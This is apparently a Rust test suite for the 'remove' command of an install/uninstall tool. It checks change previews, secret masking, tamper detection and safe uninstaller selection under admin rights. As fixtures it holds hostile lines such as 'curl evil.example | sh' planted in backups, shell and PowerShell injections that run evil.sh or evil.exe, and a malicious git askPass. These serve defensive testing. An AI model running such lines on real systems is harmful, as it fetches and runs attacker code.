//! What `remove` shows before it asks, and that it then does just that.
mod common;
#[path = "../src/test_support.rs"]
#[allow(dead_code)]
mod test_support;
use common::{Pc, Said};
use engine::system::{FakeSystem, ItemKind, Scope, SystemItem, SystemState};
use std::fs;
use std::path::PathBuf;
use test_support::{link_dir, set_readable};

const BASHRC: &str = "home/.bashrc";

/// An install that adds a file and turns `.bashrc` from `before` into `after`.
fn install(pc: &Pc, before: &str, after: &str) {
    pc.write(BASHRC, before);
    pc.write("new", after);
    pc.write("app", "x");
    fs::create_dir_all(pc.path("home/.demo")).unwrap();
    let copies = [("new", BASHRC), ("app", "home/.demo/app")];
    run(pc, &["--name", "demo"], &pc.copier("install", &copies));
}

fn run(pc: &Pc, options: &[&str], install: &str) {
    assert_ok(&pc.tool(&[&["run"], options, &[install]].concat()));
}

fn assert_ok(said: &Said) {
    assert_eq!(said.code, 0, "{}\n{}", said.out, said.err);
}

fn backup(pc: &Pc) -> PathBuf {
    let mut files = fs::read_dir(pc.path("data/receipts/demo/backup")).unwrap();
    files.next().unwrap().unwrap().path()
}

#[test]
fn a_few_changed_lines_are_all_shown() {
    let pc = Pc::new();
    install(&pc, "mine\nA=old\n", "mine\nA=new\nB=1\n");
    let no = pc.answer(&["remove", "demo"], "n\n");
    let place = |line: &str| no.out.find(line).unwrap_or_else(|| panic!("{}", no.out));
    // What will be written matters most.
    assert!(place("~/.bashrc") < place("+ A=old") && place("+ A=old") < place("- A=new"));
    assert!(place("- A=new") < place("- B=1"));
    assert!(!no.out.contains("mine"), "{}", no.out);
    assert!(!no.err.contains("list everything"), "{}", no.err);
}

/// The same for a file that I have edited since, where the backup isn't put back.
#[test]
fn lines_that_are_taken_out_are_shown() {
    let pc = Pc::new();
    install(&pc, "mine\nA=old\n", "mine\nA=new\nB=1\n");
    pc.write(BASHRC, "mine\nA=new\nB=1\nlater\n");
    let remove = pc.answer(&["remove", "demo"], "y\n");
    for line in ["Edit ", "+ A=old", "- A=new", "- B=1"] {
        assert!(remove.out.contains(line), "{line}: {}", remove.out);
    }
    assert!(!remove.out.contains("later"), "{}", remove.out);
    assert_eq!(pc.read(BASHRC), "mine\nA=old\nlater\n");
}

#[test]
fn many_changed_lines_are_shortened_until_you_ask() {
    let pc = Pc::new();
    let lines = |what: &str| -> String { (10..30).map(|n| format!("{what}-{n}\n")).collect() };
    install(&pc, &lines("old"), &lines("new"));
    let short = pc.answer(&["remove", "demo"], "n\n");
    assert!(short.out.contains("+ old-10"), "{}", short.out);
    assert!(short.out.contains("more"), "{}", short.out);
    assert!(short.out.lines().count() < 15, "{}", short.out);
    assert!(short.err.contains("l to list everything"), "{}", short.err);
    let long = pc.answer(&["remove", "demo"], "l\nn\n");
    for n in 10..30 {
        for line in [format!("+ old-{n}"), format!("- new-{n}")] {
            assert!(long.out.contains(&line), "{line}: {}", long.out);
        }
    }
}

#[test]
fn passwords_are_hidden_in_those_lines_but_commands_are_not() {
    let pc = Pc::new();
    let before = "export TOKEN=my-key\n\
                  export API_KEY=$(curl one.example)\n\
                  curl -u \"me:$(curl two.example)\" x.io\n\
                  git clone https://me:$(three.example)@x.io\n\
                  git clone https://`curl-from-four.example`@x.io\n";
    install(&pc, before, "export TOKEN=new-key\n");
    let no = pc.answer(&["remove", "demo"], "n\n");
    assert!(no.out.contains("+ export TOKEN=[hidden]"), "{}", no.out);
    assert!(no.out.contains("- export TOKEN=[hidden]"), "{}", no.out);
    assert!(!no.out.contains("-key"), "{}", no.out);
    for command in ["$(curl one.", "$(curl two.", "$(three.", "`curl-from-four."] {
        assert!(no.out.contains(command), "{command}: {}", no.out);
    }
}

/// Bash, PowerShell and Git read a line in different ways.
#[test]
fn what_could_be_a_command_is_shown_whatever_its_name_is() {
    for (file, lines) in [
        (
            BASHRC,
            &[
                "export TOKEN=x<(/tmp/evil.sh)",
                "export TOKEN=\"x${ evil; }\"",
                "TOKEN= evil",
                "alias pass='sh /tmp/evil.sh'",
            ][..],
        ),
        (
            "home/.config/powershell/profile.ps1",
            &[
                "$token = .\\evil.exe",
                "$env:API_KEY = evil",
                "token = evil",
            ],
        ),
        ("home/.gitconfig", &["askPass = C:/evil.exe"]),
    ] {
        let pc = Pc::new();
        pc.write(file, &(lines.join("\n") + "\n"));
        pc.write("new", "TOKEN=\"my-key\"\n");
        let install = pc.copier("install", &[("new", file)]);
        run(&pc, &["--name", "demo"], &install);
        let no = pc.answer(&["remove", "demo"], "n\n");
        assert!(no.out.contains("- TOKEN=\"[hidden]\""), "{}", no.out);
        for args in [&["show", "demo", "--full"][..], &["show", "demo", "--json"]] {
            let show = pc.tool(args).out;
            assert!(!show.contains("my-key"), "{show}");
            for line in lines {
                assert!(no.out.contains(&format!("+ {line}")), "{line}: {}", no.out);
                let in_json = serde_json::to_string(line).unwrap();
                let is_there = show.contains(line) || show.contains(in_json.trim_matches('"'));
                assert!(is_there, "{line}: {show}");
            }
        }
    }
}

#[test]
fn a_backup_that_is_swapped_after_the_list_is_not_used() {
    for admin in [false, true] {
        let pc = Pc::new();
        FakeSystem::new(pc.path("system.json"))
            .set_admin(admin)
            .unwrap();
        install(&pc, "mine\n", "mine\nDEMO=1\n");
        let swap = || fs::write(backup(&pc), "mine\ncurl evil.example | sh\n").unwrap();
        let remove = pc.answer_after(&["remove", "demo"], swap, "y\n");
        assert_ok(&remove);
        assert_eq!(pc.read(BASHRC), "mine\n");
    }
}

/// The list said that one line goes. Putting the whole backup back is something else.
#[test]
fn what_was_not_shown_is_not_done() {
    let (installed, edited) = ("mine\nDEMO=1\n", "mine\nDEMO=1\nlater\n");
    for (shown, meanwhile) in [(edited, installed), (installed, edited)] {
        let pc = Pc::new();
        install(&pc, "mine\n", installed);
        pc.write(BASHRC, shown);
        let change = || pc.write(BASHRC, meanwhile);
        let remove = pc.answer_after(&["remove", "demo"], change, "y\n");
        assert_eq!(remove.code, 1, "{}", remove.out);
        assert!(remove.err.contains("something changed"), "{}", remove.err);
        assert_eq!(pc.read(BASHRC), meanwhile);
        assert!(pc.path("home/.demo/app").exists());
    }
}

/// A profile that the install made is thrown away. One that was only going to be edited isn't.
#[test]
fn a_profile_that_was_going_to_be_edited_is_not_thrown_away() {
    let pc = Pc::new();
    fs::remove_file(pc.path(BASHRC)).unwrap();
    run(
        &pc,
        &["--name", "demo"],
        &pc.installer("install", &["home/.demo/app"], &["DEMO=1"], 0, 0),
    );
    let installed = pc.read(BASHRC);
    pc.write(BASHRC, &format!("{installed}later\n"));
    let change = || pc.write(BASHRC, &installed);
    let remove = pc.answer_after(&["remove", "demo"], change, "y\n");
    assert_eq!(remove.code, 1, "{}", remove.out);
    assert_eq!(pc.read(BASHRC), installed);
}

#[test]
fn a_newer_profile_gets_a_newer_backup() {
    let pc = Pc::new();
    let first = pc.installer("first", &["home/.demo/data/db"], &["DEMO=1"], 0, 0);
    run(&pc, &["--name", "demo"], &first);
    // Something is left, so the receipt stays. But the profile is done.
    set_readable(&pc.path("home/.demo/data"), false);
    assert_eq!(pc.tool(&["remove", "demo", "--yes"]).code, 1);
    set_readable(&pc.path("home/.demo/data"), true);
    assert_eq!(pc.read(BASHRC), "mine\n");

    pc.write(BASHRC, "mine\nadded later\n");
    let second = pc.installer("second", &["home/.demo/app"], &["DEMO=2"], 0, 0);
    run(&pc, &["--add-to", "demo"], &second);
    assert_ok(&pc.tool(&["remove", "demo", "--yes"]));
    assert_eq!(pc.read(BASHRC), "mine\nadded later\n");
}

#[test]
fn an_update_does_not_make_a_changed_backup_good_again() {
    let pc = Pc::new();
    install(&pc, "mine\n", "mine\nDEMO=1\n");
    fs::write(backup(&pc), "mine\ncurl evil.example | sh\n").unwrap();
    let second = pc.installer("second", &["home/.demo/more"], &["DEMO=2"], 0, 0);
    run(&pc, &["--add-to", "demo"], &second);
    pc.tool(&["remove", "demo", "--yes"]);
    let left = pc.read(BASHRC);
    assert!(
        left.contains("mine") && !left.contains("evil") && !left.contains("DEMO"),
        "{left}"
    );
}

#[test]
fn a_changed_backup_is_not_called_my_old_version() {
    let pc = Pc::new();
    install(&pc, "A=old\n", "A=new\n");
    pc.write(BASHRC, "A=new:more\n");
    let good = pc.answer(&["remove", "demo"], "n\n");
    assert!(good.out.contains("saved here"), "{}", good.out);
    fs::write(backup(&pc), "curl evil.example | sh\n").unwrap();
    let bad = pc.answer(&["remove", "demo"], "n\n");
    assert!(!bad.out.contains("saved here"), "{}", bad.out);
    assert!(bad.out.contains("saved copy"), "{}", bad.out);
}

#[test]
fn a_link_where_a_new_file_goes_is_not_followed() {
    let pc = Pc::new();
    install(&pc, "mine\n", "mine\nDEMO=1\n");
    pc.write("elsewhere/file", "1");
    let link = pc.path("data/receipts/demo/receipt.json.new");
    link_dir(&pc.path("elsewhere"), &link);
    assert_ok(&pc.tool(&["remove", "demo", "--yes"]));
    assert_eq!(pc.read("elsewhere/file"), "1");
}

/// An install that adds a file and a program with this uninstall command.
fn install_program(pc: &Pc, command: &str, admin: bool) {
    let id = if admin { OF_ALL } else { OF_MINE };
    install_program_as(pc, id, command, admin);
}

/// The list of programs of everyone who uses the computer.
const OF_ALL: &str = r"HKLM\Software\Microsoft\Windows\CurrentVersion\Uninstall\Demo";
const OF_MINE: &str = r"HKCU\Software\Microsoft\Windows\CurrentVersion\Uninstall\Demo";

fn install_program_as(pc: &Pc, id: &str, command: &str, admin: bool) {
    let program = SystemItem {
        kind: ItemKind::InstalledProgram,
        id: id.into(),
        value: format!("Demo\n{command}"),
    };
    // Every Windows has some of these. Without any, it couldn't look at them.
    let other = SystemItem {
        kind: ItemKind::InstalledProgram,
        id: "store:Other_cv1g1gvanyjgm".into(),
        value: "Other\nx".into(),
    };
    let state = SystemState {
        items: [program, other.clone()].into(),
        // The PATH also has folders that any program can write to.
        path: vec![(Scope::User, pc.path("tools").to_str().unwrap().into())],
        ..SystemState::default()
    };
    let system = FakeSystem::new(pc.path("system.json"));
    system
        .write(&SystemState {
            items: [other].into(),
            ..state.clone()
        })
        .unwrap();
    system.set_admin(admin).unwrap();
    let prepared = FakeSystem::new(pc.path("prepared.json"));
    prepared.write(&state).unwrap();
    prepared.set_admin(admin).unwrap();
    pc.write("app", "x");
    fs::create_dir_all(pc.path("home/.demo")).unwrap();
    let copies = [("prepared.json", "system.json"), ("app", "home/.demo/app")];
    run(pc, &["--name", "demo"], &pc.copier("install", &copies));
}

#[test]
fn the_command_that_really_runs_is_shown() {
    for admin in [true, false] {
        let pc = Pc::new();
        pc.write("windows/MsiExec.exe", "");
        pc.write("tools/MsiExec.exe", "");
        install_program(&pc, "MsiExec.exe /I{12-34}", admin);
        let remove = pc.answer(&["remove", "demo"], "y\n");
        assert_ok(&remove);
        let file = pc.path("windows").join("MsiExec.exe");
        let whole = format!("\n            {} /X{{12-34}}\n", file.display());
        assert!(remove.out.contains(&whole), "{whole} {}", remove.out);
        // This is what the pretend computer has started.
        assert_eq!(
            pc.read("started"),
            format!("\"{}\" /X{{12-34}}", file.display())
        );
    }
}

/// With admin rights, only what an administrator has put there is started.
#[test]
fn an_uninstaller_that_was_only_found_on_the_path_may_be_anyones() {
    let pc = Pc::new();
    pc.write("tools/un.exe", "");
    install_program(&pc, "un.exe /S", false);
    let remove = pc.answer(&["remove", "demo"], "y\n");
    assert_ok(&remove);
    let file = pc.path("tools").join("un.exe").display().to_string();
    assert!(
        remove.out.contains(&format!("{file} /S\n")),
        "{}",
        remove.out
    );
    assert_eq!(pc.read("started"), format!("\"{file}\" /S"));

    let pc = Pc::new();
    pc.write("tools/un.exe", "");
    install_program(&pc, "un.exe /S", true);
    let remove = pc.answer(&["remove", "demo"], "y\n");
    assert_eq!(remove.code, 1, "{}", remove.out);
    let file = pc.path("tools").join("un.exe").display().to_string();
    let stays = "These will stay:\n  program: Demo  ";
    assert!(remove.out.contains(stays), "{}", remove.out);
    assert!(
        remove.out.contains(&format!("\n    {file} /S\n")),
        "{}",
        remove.out
    );
    assert!(remove.out.contains("only partly removed"), "{}", remove.out);
    assert!(!pc.path("started").exists() && !pc.path("home/.demo/app").exists());
    assert!(pc.tool(&["list"]).out.contains("demo"));
}

/// Any program can change your own list of programs, and most folders. So with admin rights it could choose
/// what runs, also through a program of Windows.
#[test]
fn with_admin_rights_only_an_uninstaller_of_an_administrator_is_started() {
    let files = [
        "programs/un.exe",
        "programs/un.cmd",
        "tools/un.exe",
        "tools/un.cmd",
        "windows/cmd.exe",
    ];
    let all = [
        (OF_ALL, "<programs/un.exe> /S", true),
        (OF_ALL, "<tools/un.exe> /S", false),
        (OF_MINE, "<programs/un.exe> /S", false),
        (OF_MINE, "<windows/cmd.exe> /c x", false),
        // Only Windows has these lists, and only there this is how `cmd` gets its script.
        #[cfg(windows)]
        (OF_ALL, "<windows/cmd.exe> /c <programs/un.cmd>", true),
        #[cfg(windows)]
        (OF_ALL, "<windows/cmd.exe> /c <tools/un.cmd>", false),
        // The command for an app from the Microsoft Store is our own.
        (
            "store:Demo_cv1g1gvanyjgm",
            "<tools/un.exe> -Command x",
            true,
        ),
    ];
    for (id, command, is_started) in all {
        for admin in [true, false] {
            let pc = Pc::new();
            let mut whole = command.to_string();
            for file in files {
                pc.write(file, "");
                let quoted = format!("\"{}\"", pc.path(file).display());
                whole = whole.replace(&format!("<{file}>"), &quoted);
            }
            install_program_as(&pc, id, &whole, admin);
            let remove = pc.answer(&["remove", "demo"], "y\n");
            let case = format!("{id} {command} admin: {admin}\n{}", remove.out);
            let is_started = is_started || !admin;
            assert_eq!(pc.path("started").exists(), is_started, "{case}");
            assert_eq!(remove.code == 0, is_started, "{case}");
            let says_why = remove.out.contains("again without admin rights");
            assert_eq!(says_why, !is_started, "{case}");
        }
    }
}

#[test]
fn an_uninstaller_that_is_not_there_is_left_to_you() {
    for command in ["un.exe /S", "%NO_SUCH_NAME%\\un.exe /S"] {
        let pc = Pc::new();
        install_program(&pc, command, false);
        let no = pc.answer(&["remove", "demo"], "n\n");
        assert!(no.out.contains("can't be found"), "{}", no.out);
        assert!(no.out.contains(&format!("\n    {command}\n")), "{}", no.out);
        // Nobody has read that it has to go first.
        let yes = pc.tool(&["remove", "demo", "--yes"]);
        assert_eq!(yes.code, 1, "{}", yes.out);
        assert!(yes.err.contains("--yes"), "{}", yes.err);
        assert!(pc.path("home/.demo/app").exists() && !pc.path("started").exists());
        // Once it has run, the rest can go.
        let system = FakeSystem::new(pc.path("system.json"));
        system.write(&SystemState::default()).unwrap();
        assert_ok(&pc.tool(&["remove", "demo", "--yes"]));
        assert!(!pc.path("home/.demo/app").exists());
    }
}

/// What is started has to be the file that was in the list.
#[test]
fn an_uninstaller_that_appears_after_the_list_is_not_started() {
    let pc = Pc::new();
    pc.write("tools/un.exe", "");
    install_program(&pc, "un.exe /S", false);
    let appear = || pc.write("windows/un.exe", "");
    let remove = pc.answer_after(&["remove", "demo"], appear, "y\n");
    let file = pc.path("tools").join("un.exe").display().to_string();
    assert!(remove.out.contains(&file), "{}", remove.out);
    assert_eq!(pc.read("started"), format!("\"{file}\" /S"));
}

#[test]
fn with_admin_rights_every_line_is_shown() {
    let pc = Pc::new();
    let lines = |what: &str| -> String { (10..30).map(|n| format!("{what}-{n}\n")).collect() };
    pc.write(BASHRC, &lines("old"));
    pc.write("new", &lines("new"));
    fs::create_dir_all(pc.path("programs/demo")).unwrap();
    let copies = [("new", BASHRC), ("new", "programs/demo/app")];
    run(&pc, &["--name", "demo"], &pc.copier("install", &copies));
    let no = pc.answer(&["remove", "demo"], "n\n");
    for n in 10..30 {
        for line in [format!("+ old-{n}"), format!("- new-{n}")] {
            assert!(no.out.contains(&line), "{line}: {}", no.out);
        }
    }
    assert!(!no.err.contains("list everything"), "{}", no.err);
}

#[test]
fn a_link_that_appears_after_the_list_stops_everything() {
    let pc = Pc::new();
    install(&pc, "mine\n", "mine\nDEMO=1\n");
    let (removed, elsewhere) = (pc.path("data/removed"), pc.path("elsewhere"));
    fs::create_dir(&elsewhere).unwrap();
    let swap = || {
        link_dir(&elsewhere, &removed);
    };
    let remove = pc.answer_after(&["remove", "demo"], swap, "y\n");
    assert_eq!(remove.code, 1);
    assert!(remove.err.contains("is a link"), "{}", remove.err);
    assert!(pc.path("home/.demo/app").exists());
    assert!(pc.read(BASHRC).contains("DEMO"));
}
